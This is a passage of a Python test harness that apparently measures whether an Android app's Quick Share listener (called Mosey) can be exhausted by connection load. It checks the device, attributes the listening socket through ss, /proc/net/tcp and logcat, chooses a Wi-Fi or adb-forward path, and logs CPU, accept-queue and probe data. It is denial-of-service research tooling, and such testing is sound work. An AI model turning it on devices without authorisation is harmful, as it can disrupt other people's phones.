            return None
        if rc is None:
            self.consecutive_failures += 1
            self.on_note("adb sample timed out (%d in a row)" % self.consecutive_failures)
            return None
        sect = self._split_sections(out)
        tasks = parse_task_block(sect.get("TASK", ""))
        if not tasks:
            # Either the app is not running, or /proc is hidden from the shell
            # user (hidepid), or the process just died. None of those should
            # stop the run: keep sampling the socket, battery and temperature,
            # and record the CPU columns as blank so the gap is visible in the
            # CSV rather than silently interpolated over.
            self.consecutive_failures += 1
            if self.consecutive_failures in (1, 5, 30):
                self.on_note("No per-thread CPU readable for pid %s at t+%.0fs "
                             "(app not running, or /proc hidden from the shell user). "
                             "CPU columns will be blank for these samples."
                             % (self.pid, time.time() - self.t0))
        else:
            self.consecutive_failures = 0

        proc_rec = parse_proc_stat_line(sect.get("PROC", "").strip())
        now = time.time()
        elapsed = (now - self._prev_time) if self._prev_time else None

        if tasks:
            self._threads_last = len(tasks)
        # num_threads is field 20 of the process's own stat line, so the thread
        # count is known every second even when the per-thread block was
        # thinned or unreadable.
        n_threads = (proc_rec or {}).get("num_threads")
        row = {
            "t_iso": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "t_rel_s": round(now - self.t0, 2),
            "phase": self.phase,
            "offered_rate": self.offered_rate,
            "pid": self.pid,
            # Whether the process is actually alive this second, rather than
            # the pid we were told about at the start. The pid column used to
            # be a stored constant, so it could not distinguish an app that had
            # been killed from one that had not, which is exactly the question
            # the 10 August run left open.
            "proc_alive": 1 if proc_rec else 0,
            "proc_starttime": (proc_rec or {}).get("starttime"),
            "n_threads": n_threads if n_threads is not None else (len(tasks) or None),
            "task_block_read": 1 if tasks else 0,
        }

        # --- per-thread CPU -------------------------------------------------
        per_thread = []
        if self._prev_tasks and elapsed:
            for tid, cur in tasks.items():
                prev = self._prev_tasks.get(tid)
                if not prev:
                    continue  # brand new thread, no baseline to difference against
                pct = cpu_percent(prev["ticks"], cur["ticks"], elapsed, self.clk_tck)
                per_thread.append((pct, tid, cur["comm"], cur.get("processor")))
            per_thread.sort(reverse=True)
        proc_pct = None
        if proc_rec and self._prev_proc and elapsed:
            proc_pct = cpu_percent(self._prev_proc["ticks"], proc_rec["ticks"],
                                   elapsed, self.clk_tck)
        if proc_pct is None and per_thread:
            proc_pct = sum(p for p, _, _, _ in per_thread)

        row["proc_cpu_pct"] = round(proc_pct, 2) if proc_pct is not None else None
        row["threads_over_50"] = sum(1 for p, _, _, _ in per_thread if p >= BUSY_THREAD_PCT)
        for i in range(3):
            if i < len(per_thread):
                p, tid, comm, cpu = per_thread[i]
                row["top%d_tid" % (i + 1)] = tid
                row["top%d_comm" % (i + 1)] = comm
                row["top%d_cpu_pct" % (i + 1)] = round(p, 2)
                row["top%d_core" % (i + 1)] = cpu
            else:
                row["top%d_tid" % (i + 1)] = None
                row["top%d_comm" % (i + 1)] = None
                row["top%d_cpu_pct" % (i + 1)] = None
                row["top%d_core" % (i + 1)] = None

        # --- accept queue ---------------------------------------------------
        # Three states, not two. "SS" missing from the reply means the command
        # did not complete, which is not the same as the socket being gone. On
        # 10 August the run declared "the listening socket disappeared" at a
        # moment when the diagnostic channel had already timed out 26 times in
        # a row, and the two are indistinguishable in the output.
        listeners = parse_ss_listening(sect.get("SS", ""))
        mine = [l for l in listeners if l["port"] == self.port]
        saw_ss = "SS" in sect
        row["accept_queue"] = mine[0]["recvq"] if mine else None
        row["backlog"] = mine[0]["sendq"] if mine else None
        row["listener_present"] = (1 if mine else 0) if saw_ss else None

        # --- the whole device, not only this app ------------------------------
        cpu_now = parse_proc_stat_cpus(sect.get("CPU", ""))
        if cpu_now and self._prev_cpu:
            busy_all, ncore_busy = [], 0
            for k, cur in cpu_now.items():
                prev = self._prev_cpu.get(k)
                if not prev:
                    continue
                d_total = cur["total"] - prev["total"]
                d_idle = cur["idle"] - prev["idle"]
                if d_total <= 0:
                    continue
                busy = 100.0 * (d_total - d_idle) / d_total
                if k == "cpu":
                    row["device_cpu_pct"] = round(busy, 2)
                else:
                    busy_all.append(busy)
                    if busy >= 50.0:
                        ncore_busy += 1
            if busy_all:
                row["cores_total"] = len(busy_all)
                row["cores_over_50"] = ncore_busy
                row["core_busiest_pct"] = round(max(busy_all), 2)
        self._prev_cpu = cpu_now or self._prev_cpu

        # --- power and heat --------------------------------------------------
        batt = parse_kv_files(sect.get("BATT", ""))
        batt_val = None
        for _p, v in batt.items():
            try:
                batt_val = float(v)
            except ValueError:
                pass
            break
        row["battery_raw"] = batt_val
        therm = parse_kv_files(sect.get("THERM", ""))
        tmax, tzone = thermal_max_c(therm)
        row["temp_max_c"] = round(tmax, 2) if tmax is not None else None
        row["temp_zone"] = tzone
        row["temp_zone_count"] = len(therm)

        # --- offered load counters, as deltas over this second ---------------
        counts = self.stats.snapshot() if self.stats else None
        if counts and self._prev_counts:
            for k in counts:
                row["d_" + k] = counts[k] - self._prev_counts[k]
        else:
            for k in (counts or {}):
                row["d_" + k] = 0
        self._prev_counts = counts

        # --- probe results in this second ------------------------------------
        if self.prober:
            with self.prober.lock:
                recs = self.prober.records[self._prev_probe_n:]
                self._prev_probe_n = len(self.prober.records)
            row["probe_n"] = len(recs)
            answered = [r["first_byte_ms"] for r in recs if r["first_byte_ms"] is not None]
            row["probe_answered"] = len(answered)
            row["probe_timeout"] = sum(1 for r in recs if r["outcome"] == "timeout")
            row["probe_first_byte_ms"] = round(max(answered), 1) if answered else None
            # Everything the probe did, not only the cases it liked. On
            # 10 August 106 of 110 probe observations were thrown away because
            # only "answered" and "timeout" were recorded, and the 106 held the
            # whole result.
            responded = [r.get("response_ms") for r in recs
                         if r.get("response_ms") is not None]
            row["probe_responded"] = len(responded)
            row["probe_response_ms"] = round(max(responded), 1) if responded else None
            row["probe_outcomes"] = "|".join(
                sorted({r.get("outcome") or "?" for r in recs})) or None
        self._prev_tasks = tasks
        self._prev_proc = proc_rec
        self._prev_time = now
        self.samples.append(row)
        if self.csv:
            self.csv.write_row(row)
        return row

    def run(self):
        """Sample on a fixed schedule until stopped or the handset is lost.

        The schedule is absolute rather than a sleep between samples, so that
        a slow round trip does not make the sampling interval drift.
        """
        next_t = time.monotonic()
        while not self.stop_flag.is_set():
            try:
                self.sample_once()
            except Exception as exc:
                self.on_note("sampler error: %s: %s" % (type(exc).__name__, exc))
            if self.device_lost:
                return
            next_t += self.period
            delay = next_t - time.monotonic()
            if delay < 0:
                next_t = time.monotonic()   # we fell behind, resynchronise
                delay = 0
            self.stop_flag.wait(delay)

    def stop(self):
        """Ask the sampling loop to finish at its next iteration."""
        self.stop_flag.set()


class CsvWriter:
    """Fixed-header CSV writer. The header is declared up front so that a run
    which dies half way through still produces a file with parseable columns."""

    FIELDS = [
        "t_iso", "t_rel_s", "phase", "offered_rate", "pid", "n_threads",
        "proc_cpu_pct", "threads_over_50",
        "top1_tid", "top1_comm", "top1_cpu_pct", "top1_core",
        "top2_tid", "top2_comm", "top2_cpu_pct", "top2_core",
        "top3_tid", "top3_comm", "top3_cpu_pct", "top3_core",
        "accept_queue", "backlog", "listener_present",
        "proc_alive", "proc_starttime", "task_block_read",
        "device_cpu_pct", "cores_total", "cores_over_50", "core_busiest_pct",
        "battery_raw", "temp_max_c", "temp_zone", "temp_zone_count",
        "d_attempted", "d_connected", "d_accepted", "d_eof", "d_refused",
        "d_timeout", "d_neterr", "d_localerr",
        "probe_n", "probe_answered", "probe_timeout", "probe_first_byte_ms",
        "probe_responded", "probe_response_ms", "probe_outcomes",
    ]

    def __init__(self, path):
        """Open the CSV and write its header immediately.

        Args:
            path: the file to write.

        Raises:
            OSError: if the file cannot be created, which is a preflight
            failure and must stop the run before any load is offered.
        """
        self.path = path
        self.lock = threading.Lock()
        self.fh = open(path, "w", encoding="utf-8", newline="")
        self.fh.write(",".join(self.FIELDS) + "\n")
        self.fh.flush()

    def write_row(self, row):
        """Write one sample as a row, in the declared column order.

        Args:
            row: a dict keyed by field name. Missing fields become empty
                cells rather than being omitted, so the columns stay aligned
                across a run in which some readings failed.
        """
        cells = []
        for f in self.FIELDS:
            v = row.get(f)
            if v is None:
                cells.append("")
            else:
                s = str(v)
                if "," in s or '"' in s:
                    s = '"' + s.replace('"', '""') + '"'
                cells.append(s)
        with self.lock:
            self.fh.write(",".join(cells) + "\n")
            self.fh.flush()

    def close(self):
        """Close the CSV, ignoring failure.

        The rows are already flushed, so a failure here cannot cost data and
        must not turn a completed run into a traceback.
        """
        try:
            self.fh.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Stage 1: preflight.
# ---------------------------------------------------------------------------


def preflight(adb, package):
    """Establish that we have exactly one usable phone, and record what it is.

    Everything here goes into the transcript because a measurement without a
    build fingerprint and a version code is not a measurement, it is an anecdote.
    """
    section("STAGE 1 of 6: PREFLIGHT")
    info = {}

    if not adb.exe:
        print("FAIL: adb was not found on your PATH.")
        print("")
        print("  macOS:  brew install --cask android-platform-tools")
        print("  Linux:  sudo apt install android-tools-adb")
        print("")
        print("Then plug the phone in, unlock it, and enable USB debugging under")
        print("Settings > System > Developer options.")
        return (None, "adb not installed")
    print("adb binary : %s" % adb.exe)
    rc, out, err = adb.raw(["version"])
    info["adb_version"] = (out.strip().splitlines() or ["unknown"])[0]
    print("adb version: %s" % info["adb_version"])

    rc, out, err = adb.raw(["devices", "-l"])
    # A timeout here is not "no phone". It is adb's own background server
    # wedged, which looks exactly like a frozen screen for the length of the
    # timeout and then blames the phone. The cure is to restart that server.
    if rc is None:
        print("")
        print("FAIL: adb did not answer within the timeout.")
        print("")
        print("The adb server on this laptop is stuck. The phone is not the problem")
        print("and nothing was measured. Fix it with:")
        print("")
        print("  1. adb kill-server")
        print("  2. adb devices          (it should list your phone)")
        print("  3. Run this script again.")
        return (None, "adb server is stuck: 'adb devices' did not answer in time")
    devices = []
    for line in out.splitlines()[1:]:
        line = line.strip()
        if not line:
            continue
        parts = line.split()
        devices.append((parts[0], parts[1] if len(parts) > 1 else "?", line))
    if not devices:
        print("")
        print("FAIL: no Android device is attached.")
        print("")
        print("  1. Plug the phone into this laptop with a data cable, not a charge-only one.")
        print("  2. Unlock the screen.")
        print("  3. Settings > System > Developer options > USB debugging: ON.")
        print("  4. Accept the 'Allow USB debugging?' prompt on the phone.")
        print("  5. Run this script again.")
        return (None, "no device attached")
    bad = [d for d in devices if d[1] != "device"]
    if bad:
        for serial, state, line in bad:
            if state == "unauthorized":
                print("")
                print("FAIL: device %s is attached but UNAUTHORIZED." % serial)
                print("  Unlock the phone and tap 'Allow' on the USB debugging prompt,")
                print("  then run this script again.")
            elif state == "offline":
                print("")
                print("FAIL: device %s is OFFLINE. Unplug and replug it, then retry." % serial)
            else:
                print("")
                print("FAIL: device %s is in state '%s'." % (serial, state))
        if len(bad) == len(devices):
            return (None, "device not usable: %s" % bad[0][1])
    good = [d for d in devices if d[1] == "device"]
    if len(good) != 1:
        print("")
        print("FAIL: %d usable devices are attached. This experiment needs exactly one," % len(good))
        print("because the measurements are per-device and would otherwise be mixed up.")
        for serial, state, line in good:
            print("   %s" % line)
        print("")
        print("Unplug the others, or rerun with --serial <serial> from the list above.")
        return (None, "%d devices attached" % len(good))
    info["serial"] = good[0][0]
    adb.serial = adb.serial or info["serial"]
    print("device     : %s" % good[0][2])

    # --- identity of the device under test --------------------------------
    props = {
        "model": "ro.product.model",
        "manufacturer": "ro.product.manufacturer",
        "device": "ro.product.device",
        "fingerprint": "ro.build.fingerprint",
        "security_patch": "ro.build.version.security_patch",
        "android_release": "ro.build.version.release",
        "sdk": "ro.build.version.sdk",
        "abi": "ro.product.cpu.abi",
    }
    for key, prop in props.items():
        info[key] = adb.getprop(prop) or "unknown"
    print("")
    print("  model            : %s %s" % (info["manufacturer"], info["model"]))
    print("  device           : %s" % info["device"])
    print("  Android          : %s (API %s), %s" % (info["android_release"], info["sdk"], info["abi"]))
    print("  build fingerprint: %s" % info["fingerprint"])
    print("  security patch   : %s" % info["security_patch"])

    # --- cores and clock ticks, needed to turn ticks into per cent ---------
    rc, out, err = adb.shell("nproc 2>/dev/null || grep -c ^processor /proc/cpuinfo")
    try:
        info["cores"] = int(out.strip().splitlines()[0])
    except (ValueError, IndexError):
        info["cores"] = None
    rc, out, err = adb.shell("getconf CLK_TCK 2>/dev/null")
    try:
        info["clk_tck"] = int(out.strip())
    except ValueError:
        info["clk_tck"] = CLK_TCK_FALLBACK
    if not info["clk_tck"] or info["clk_tck"] <= 0:
        info["clk_tck"] = CLK_TCK_FALLBACK
    print("  CPU cores        : %s" % info["cores"])
    print("  CLK_TCK          : %s (ticks per second, for the CPU maths)" % info["clk_tck"])

    # --- the app under test -------------------------------------------------
    rc, out, err = adb.shell("pm list packages %s" % package)
    if package not in out:
        print("")
        print("FAIL: package %s is not installed on this device." % package)
        print("Install the Mosey build under test and run this script again.")
        return (None, "package not installed")
    rc, out, err = adb.shell("dumpsys package %s | grep -E 'versionCode|versionName|userId=' | head -20" % package)
    vcode = vname = uid = None
    m = re.search(r"versionCode=(\S+)", out)
    if m:
        vcode = m.group(1)
    m = re.search(r"versionName=(\S+)", out)
    if m:
        vname = m.group(1)
    m = re.search(r"userId=(\d+)", out)
    if m:
        uid = int(m.group(1))
    info["package"] = package
    info["version_code"] = vcode or "unknown"
    info["version_name"] = vname or "unknown"
    info["uid"] = uid
    print("")
    print("  package          : %s" % package)
    print("  versionCode      : %s" % info["version_code"])
    print("  versionName      : %s" % info["version_name"])
    print("  app uid          : %s" % (uid if uid is not None else "unknown"))

    # --- is it running? -----------------------------------------------------
    info["pids"] = find_pids(adb, package)
    print("  running pids     : %s" % (info["pids"] or "NONE (app not running)"))

    # --- root, which the falsifier prefers but does not require -------------
    rc, out, err = adb.su("id")
    info["root"] = "uid=0" in out
    adb.su_available = info["root"]
    print("  root (su)        : %s" % ("available" if info["root"] else
                                       "NOT available, non-root fallbacks will be used"))

    # --- where the battery counter lives on this device ---------------------
    info["battery_path"] = find_battery_path(adb)
    print("  battery current  : %s" % (info["battery_path"] or "not found on this device"))
    rc, out, err = adb.shell("grep -H . /sys/class/thermal/thermal_zone*/type 2>/dev/null")
    zones = parse_kv_files(out)
    info["thermal_zones"] = len(zones)
    print("  thermal zones    : %d readable" % len(zones))
    if zones:
        listing = ", ".join(sorted(set(v for v in zones.values()))[:12])
        print("    zone types     : %s%s" % (listing, " ..." if len(zones) > 12 else ""))

    return (info, None)


def find_pids(adb, package):
    """All pids belonging to the package. More than one means the app runs
    several processes; we sample the one that owns the listening socket."""
    rc, out, err = adb.shell("pidof %s" % package)
    pids = []
    for tok in out.split():
        try:
            pids.append(int(tok))
        except ValueError:
            pass
    if not pids:
        # Older or stripped builds may not have pidof; fall back to ps.
        rc, out, err = adb.shell("ps -A -o PID,NAME 2>/dev/null | grep -F %s" % package)
        for line in out.splitlines():
            parts = line.split()
            if len(parts) >= 2 and parts[1].startswith(package):
                try:
                    pids.append(int(parts[0]))
                except ValueError:
                    pass
    return sorted(set(pids))


def find_battery_path(adb):
    """Find a sysfs file reporting battery current on this handset.

    Args:
        adb: the Adb wrapper to read through.

    Returns:
        The path to a readable ``current_now`` file, or None if none was
        found, in which case the battery column is simply absent. The two
        well-known paths are tried first and a glob is the fallback, because
        the node's name varies by vendor.
    """
    candidates = [
        "/sys/class/power_supply/battery/current_now",
        "/sys/class/power_supply/bms/current_now",
    ]
    for path in candidates:
        rc, out, err = adb.shell("cat %s 2>/dev/null" % path)
        if out.strip() and re.match(r"^-?\d+$", out.strip().splitlines()[0]):
            return path
    rc, out, err = adb.shell("grep -H . /sys/class/power_supply/*/current_now 2>/dev/null")
    kv = parse_kv_files(out)
    for path, val in kv.items():
        if re.match(r"^-?\d+$", val):
            return path
    return None


# ---------------------------------------------------------------------------
# Stage 2: the falsifier. If there is no listening socket then the whole
# premise is wrong and there is nothing to measure, so this runs before any
# load is offered and before any time is spent.
# ---------------------------------------------------------------------------


def find_listener(adb, package, pids):
    """Locate Mosey's listening TCP socket, and say how we know it is Mosey's.

    Four routes, tried in order of evidential strength:
      1. `su -c 'ss -ltnp'`, which names the owning pid directly. This is what
         the experiment specification calls for.
      2. `ss -ltnp` without root, in case the shell user can already see it.
      3. /proc/net/tcp and tcp6, matching the app's uid. Android gives every
         app its own uid, so this attributes the socket just as firmly.
      4. Mosey's own logcat line, "Server is now listening on port: N". Weakest,
         because it is what the app claims rather than what the kernel says,
         but it is better than nothing and it is a useful cross-check.
    """
    result = {"found": False, "port": None, "wildcard": None, "method": None,
              "evidence": "", "recvq": None, "backlog": None, "uid": None,
              # Every route records what it actually saw, whether or not it
              # succeeded. Without this a negative result is unreadable: there
              # is no way to tell "nothing is listening" from "ss is not on
              # this build" from "we never looked".
              "attempts": []}

    def try_ss(as_root):
        """Attempt one route to the socket table and record what it returned.

        Args:
            as_root: try through ``su`` if true, as the ordinary shell user
                if false. The root route is what attributes the socket to a
                process; the non-root route is the documented fallback that
                loses the attribution.

        Returns:
            The parsed listening sockets, or None where this route could not
            produce a socket table. Every attempt is appended to
            ``result["attempts"]`` whether it worked or not, so that the
            transcript can show what each discovery route actually saw.
        """
        if as_root:
            rc, out, err = adb.su("ss -ltnp")
        else:
            rc, out, err = adb.shell("ss -ltnp")
        result["attempts"].append(
            {"route": "ss -ltnp" + (" as root" if as_root else ""),
             "rc": rc, "bytes_out": len(out), "head": (out + err).strip()[:600]})
        if not out.strip() or "not found" in (out + err).lower():
            return None
        # ATTRIBUTION IS MANDATORY. A listening socket is only Mosey's if we can
        # show it is Mosey's, either by pid or by the process name in the users
        # column. Without that check the adb daemon's own port 5037, or any
        # other listener on the phone, would be reported as the target, and the
        # whole experiment would then be aimed at the wrong socket. An
        # unattributed socket is treated as no socket at all.
        return (attribute_sockets(parse_ss_listening(out), pids, package), out)

    for as_root, label in ((True, "su -c 'ss -ltnp'"), (False, "ss -ltnp (no root)")):
        if as_root and not adb.su_available:
            continue
        try:
            got = try_ss(as_root)
        except DeviceLost:
            raise
        if got:
            socks, raw = got
            if socks:
                s = socks[0]
                result.update({"found": True, "port": s["port"], "wildcard": s["wildcard"],
                               "method": label, "evidence": raw.strip(),
                               "recvq": s["recvq"], "backlog": s["sendq"]})
                return result

    # Route 3: /proc/net/tcp by uid.
    #
    # Four ways to learn the uid, because on 10 August the first one alone
    # returned nothing and route 3 was skipped in silence. The negative result
    # then rested on two routes instead of four, and nothing in the output said
    # so. Any of these is authoritative; we take the first that answers.
    uid = None
    for cmd, pat in (
            ("dumpsys package %s | grep -m1 userId=" % package, r"userId=(\d+)"),
            ("pm list packages -U %s" % package, r"uid:(\d+)"),
            ("stat -c %%u /data/data/%s" % package, r"^(\d+)"),
            ("dumpsys package %s" % package, r"userId=(\d+)")):
        try:
            rc, out, err = adb.shell(cmd)
        except DeviceLost:
            raise
        m = re.search(pat, out.strip(), re.M)
        if m:
            uid = int(m.group(1))
            result["uid_method"] = cmd
            break
    result["uid"] = uid
    if uid is not None:
        cmd = "cat /proc/net/tcp /proc/net/tcp6 2>/dev/null"
        rc, out, err = adb.shell(cmd)
        if not out.strip() and adb.su_available:
            rc, out, err = adb.su(cmd)
        socks = parse_proc_net_tcp(out, uid_filter=uid)
        if socks:
            s = socks[0]
            result.update({"found": True, "port": s["port"], "wildcard": s["wildcard"],
                           "method": "/proc/net/tcp[6] matched on app uid %d" % uid,
                           "evidence": "\n".join(
                               l for l in out.splitlines() if " 0A " in l)[:4000],
                           "recvq": s["recvq"], "backlog": s["sendq"]})
            return result

    # Route 4: the app's own log line. Weakest evidence, because it is what the
    # app said rather than what the kernel says, so prefer a line that actually
    # names Mosey before falling back to any "listening on port" line.
    rc, out, err = adb.shell("logcat -d -t 4000 2>/dev/null | grep -i 'listening on port'")
    named = [l for l in out.splitlines() if "osey" in l]
    m = re.search(r"listening on port:?\s*(\d+)", "\n".join(named) or out, re.I)
    if m:
        result.update({"found": True, "port": int(m.group(1)), "wildcard": None,
                       "method": "logcat line from the app itself (weak attribution)",
                       "evidence": out.strip()[:2000]})
        return result
    return result


def stage_falsifier(adb, package, info, retry_wait):
    """Stage 2: establish that there is a listening socket to load at all.

    Runs before any load is offered. If Mosey is not listening then there is
    no attack surface, the hypothesis is untestable on this build, and the run
    must say so rather than spend eight minutes producing a negative it did
    not measure.

    Args:
        adb: the Adb wrapper.
        package: the package under test.
        info: the run's information dict, updated in place with the PIDs and
            with what each discovery route saw.
        retry_wait: seconds to wait before the second attempt when there is no
            terminal to prompt at.

    Returns:
        The chosen listening socket as a dict, or None if nothing is
        listening, in which case the caller exits EXIT_FALSIFIED.
    """
    section("STAGE 2 of 6: THE FALSIFIER (is there anything listening at all?)")
    print("This runs before anything else because if Mosey is not listening then")
    print("there is no attack surface, the hypothesis is untestable on this build,")
    print("and there is no point spending about eight minutes finding that out slowly.")
    print("")

    for attempt in (1, 2):
        pids = find_pids(adb, package)
        info["pids"] = pids
        if not pids:
            print("Mosey is not running (no pid for %s)." % package)
        else:
            print("Mosey pids: %s" % pids)
        res = find_listener(adb, package, pids)
        if res["found"]:
            print("")
            print("LISTENING SOCKET FOUND")
            print("  port            : %d" % res["port"])
            if res["wildcard"] is True:
                print("  bound to        : WILDCARD (0.0.0.0 / [::]), i.e. every interface")
                print("                    This matches Ln;->run() constructing")
                print("                    new InetSocketAddress(0). The listener is reachable")
                print("                    from Wi-Fi, USB tethering and loopback, not only from")
                print("                    the AWDL link it is meant to serve.")
            elif res["wildcard"] is False:
                print("  bound to        : a SPECIFIC interface address, not the wildcard.")
                print("                    Reachability is therefore narrower than the bytecode")
                print("                    reading suggested. Record this, it matters.")
            else:
                print("  bound to        : unknown (this discovery route cannot tell)")
            print("  attribution     : %s" % res["method"])
            if res["recvq"] is not None:
                print("  accept queue    : %s currently queued, backlog limit %s"
                      % (res["recvq"], res["backlog"]))
            print("")
            print("  raw evidence:")
            for line in (res["evidence"] or "").splitlines()[:20]:
                print("    %s" % line)
            return res

        print("")
        print("No listening socket could be attributed to %s." % package)
        # Say what each route actually saw. Without this the negative is
        # unreadable: "nothing is listening", "ss is not on this build" and
        # "we never looked" all print the same sentence.
        print("")
        print("  what each discovery route saw:")
        for a in res.get("attempts") or []:
            print("    %-22s exit %-4s %5d bytes back"
                  % (a["route"], a["rc"], a["bytes_out"]))
            if a["head"]:
                for line in a["head"].splitlines()[:3]:
                    print("        | %s" % line)
        print("    %-22s %s" % ("app uid",
              ("%d, via %s" % (res["uid"], res.get("uid_method", "?")))
              if res.get("uid") is not None else
              "NOT RESOLVED, so the /proc/net/tcp route was skipped"))
        if attempt == 1:
            print("")
            print("  ACTION NEEDED ON THE PHONE:")
            print("    1. Unlock the phone.")
            print("    2. Open Quick Share (Settings > Google > Devices & sharing > Quick Share,")
            print("       or pull down Quick Settings and tap Quick Share).")
            print("    3. Set 'Receiving' to Everyone (or 'Everyone for 10 minutes').")
            print("    4. Leave that screen OPEN. Mosey only listens while receiving is on.")
            print("")
            if sys.stdin is not None and sys.stdin.isatty():
                try:
                    input("  Press Enter when receiving is enabled, and it will retry once... ")
                except (EOFError, KeyboardInterrupt):
                    print("")
            else:
                print("  Waiting %d seconds, then retrying once." % retry_wait)
                time.sleep(retry_wait)
            print("  Retrying...")
    return res


# ---------------------------------------------------------------------------
# Transport selection: how do we reach the phone's port from the laptop?
# ---------------------------------------------------------------------------


def parse_target(target):
    """Parse host:port or [v6%scope]:port into (host, port)."""
    t = target.strip()
    if t.startswith("["):
        host, _, port = t.rpartition("]:")
        host = host.lstrip("[")
    else:
        host, _, port = t.rpartition(":")
    return host, int(port)


def device_wifi_ip(adb):
    """The phone's Wi-Fi IPv4, if it has one. Used to prefer a real network
    path over the USB tunnel, because a real path is a more faithful model of
    the attack and does not put adbd in the middle of the timing."""
    for iface in ("wlan0", "wlan1"):
        rc, out, err = adb.shell("ip -f inet addr show %s 2>/dev/null" % iface)
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", out)
        if m:
            return m.group(1)
    return None


def can_connect(host, port, timeout=2.0):
    """Test whether one TCP connection to a host and port succeeds.

    Args:
        host: the host to reach.
        port: the port to reach.
        timeout: seconds to allow. Default 2.0, short because this is a
            reachability check during transport selection and not a
            measurement.

    Returns:
        True if the handshake completed. False on a resolution failure, a
        refusal or a timeout, all of which mean this transport is unusable.
    """
    try:
        ai = socket.getaddrinfo(host, port, 0, socket.SOCK_STREAM)[0]
    except socket.gaierror:
        return False
    s = socket.socket(ai[0], ai[1], ai[2])
    s.settimeout(timeout)
    try:
        s.connect(ai[4])
        return True
    except OSError:
        return False
    finally:
        try:
            s.close()
        except Exception:
            pass


class Transport:
    """Holds the laptop-side endpoint and tears down any adb forward at exit."""

    def __init__(self, adb, kind, host, port, device_port,
                 forward_spec=None, caveat=""):
        """Record how the load will reach the handset.

        Args:
            adb: the Adb wrapper, needed to remove a forward on close.
            kind: "direct" for the handset's own address, "adb" for a
                forwarded local port.
            host: the host the load connects to.
            port: the port the load connects to.
            device_port: the port the handset is actually listening on, which
                differs from ``port`` when a forward is in use.
            forward_spec: the adb forward specification to remove on close, or
                None for a direct transport.
            caveat: a sentence recorded in the transcript naming what this
                transport does not prove, for example that a forwarded port
                shares the debug channel with the sampler.
        """
        self.adb = adb
        self.kind = kind
        self.host = host
        self.port = port
        self.device_port = device_port
        self.forward_spec = forward_spec
        self.caveat = caveat

    def addrinfo(self):
        """Resolve the transport target once, for the load and the probe.

        Returns:
            The first getaddrinfo tuple for the configured host and port.

        Raises:
            socket.gaierror: if the target cannot be resolved, which is a
            transport failure and must stop the run before load is offered.
        """
        return socket.getaddrinfo(self.host, self.port, 0, socket.SOCK_STREAM)[0]

    def close(self):
        """Tear down an adb forward if one was created.

        Returns:
            None. Failure is ignored: the run is over by the time this is
            called, and a stale forward is a tidiness problem rather than a
            result problem.
        """
        if self.forward_spec:
            try:
                self.adb.raw(["forward", "--remove", self.forward_spec])
            except Exception:
                pass


def setup_transport(adb, device_port, requested, explicit_target):
    """Choose and establish the path from laptop to phone port.

    direct: straight to the phone's Wi-Fi address. Highest fidelity, because
            nothing sits between the laptop's SYN and the phone's kernel.
    adb   : tunnel through `adb forward`, which works over USB with no network
            at all. adbd relays, so a laptop-side connect() succeeds as soon as
            the LOCAL adb server accepts; a device-side refusal then appears as
            an immediate close, which is why the load generator counts those
            separately.
    """
    section("STAGE 3 of 6: TRANSPORT")
    if explicit_target:
        host, port = parse_target(explicit_target)
        if port != device_port:
            # The app was restarted and is now listening somewhere else. Keep
            # the operator's host, follow the app's new port. Firing at the old
            # port would quietly measure nothing at all.
            print("The listening port has moved to %d, so the target you gave (%s port %d)"
                  % (device_port, host, port))
            print("is stale. Keeping your host and following the app to its new port.")
            port = device_port
        print("Using the target you gave on the command line: %s port %d" % (host, port))
        return Transport(adb, "direct", host, port, port,
                         caveat="operator-specified target")

    if requested in ("auto", "direct"):
        ip = device_wifi_ip(adb)
        if ip:
            print("Phone Wi-Fi address: %s" % ip)
            print("Testing whether %s:%d is reachable from this laptop..." % (ip, device_port))
            if can_connect(ip, device_port, timeout=2.0):
                print("Reachable. Using the DIRECT network path, which is the faithful one:")
                print("nothing sits between this laptop's SYN and the phone's kernel.")
                return Transport(adb, "direct", ip, device_port, device_port,
                                 caveat="direct Wi-Fi path")
            print("Not reachable (different network, or client isolation on the access point).")
        else:
            print("The phone has no Wi-Fi IPv4 address, so there is no direct path to try.")
        if requested == "direct":
            print("")
            print("--transport direct was requested but no direct path exists. Stopping.")
            return None

    # adb forward. tcp:0 asks adb to allocate a free local port and print it.
    rc, out, err = adb.raw(["forward", "tcp:0", "tcp:%d" % device_port])
    local_port = None
    try:
        local_port = int((out or "").strip().splitlines()[0])
    except (ValueError, IndexError):
        pass
    if not local_port:
        # Older adb does not support tcp:0, so pick a port ourselves.
        probe = socket.socket()
        probe.bind(("127.0.0.1", 0))
        local_port = probe.getsockname()[1]
        probe.close()
        rc, out, err = adb.raw(["forward", "tcp:%d" % local_port, "tcp:%d" % device_port])
        if rc != 0:
            print("FAIL: could not set up adb forward: %s" % (err.strip() or out.strip()))
            return None
    print("Using adb forward: 127.0.0.1:%d -> device tcp:%d" % (local_port, device_port))
    print("")
    print("NOTE, and this matters when you read the numbers: the load is tunnelled")
    print("over USB through adbd. A connect() from this laptop completes against the")
    print("local adb server, so 'connected' alone does not prove the phone accepted.")
    print("The script therefore counts connections that are closed immediately after")
    print("connecting as refusals rather than successes, and the TLS probe, which")
    print("needs a real reply from the app, is the honest measure of service.")
    print("If the phone and this laptop can be put on the same Wi-Fi network, rerun")
    print("with --transport direct for a cleaner measurement.")
    return Transport(adb, "adb", "127.0.0.1", local_port, device_port,
                     forward_spec="tcp:%d" % local_port,
                     caveat="load tunnelled over adb forward via USB")


# ---------------------------------------------------------------------------
# Stages 4 and 5: baseline, then the sweep.
# ---------------------------------------------------------------------------


EMPTY_SUMMARY_ROW = {
    # Every key the table renderers, the printing and the conclusion may ask
    # for. Declared once so that a phase which produced no samples at all still
    # returns a row of the same shape, instead of a KeyError three stages later
    # when the phone has already been unplugged.
    "phase": None, "offered_rate": None, "duration_s": None, "samples": 0,
    "achieved_rate": None, "attempted": 0, "accepted": 0, "refused": 0,
    "eof": 0, "timeouts": 0, "neterr": 0, "localerr": 0,
    "busiest_cpu_pct": None, "busiest_peak_pct": None, "busiest_comm": None,
    "proc_cpu_pct": None, "threads_over_50": None, "accept_queue_max": None,
    "battery_mean": None, "temp_mean_c": None, "temp_max_c": None,
    "probe_sent": 0, "probe_ok": 0, "probe_timeout": 0,
    "probe_p50_ms": None, "probe_p95_ms": None, "probe_max_ms": None,
    "probe_responded": 0, "probe_resp_p50_ms": None, "probe_resp_max_ms": None,
    "coverage": None,
    "recovery_s": None, "accept_queue_med": None, "accept_queue_end": None,
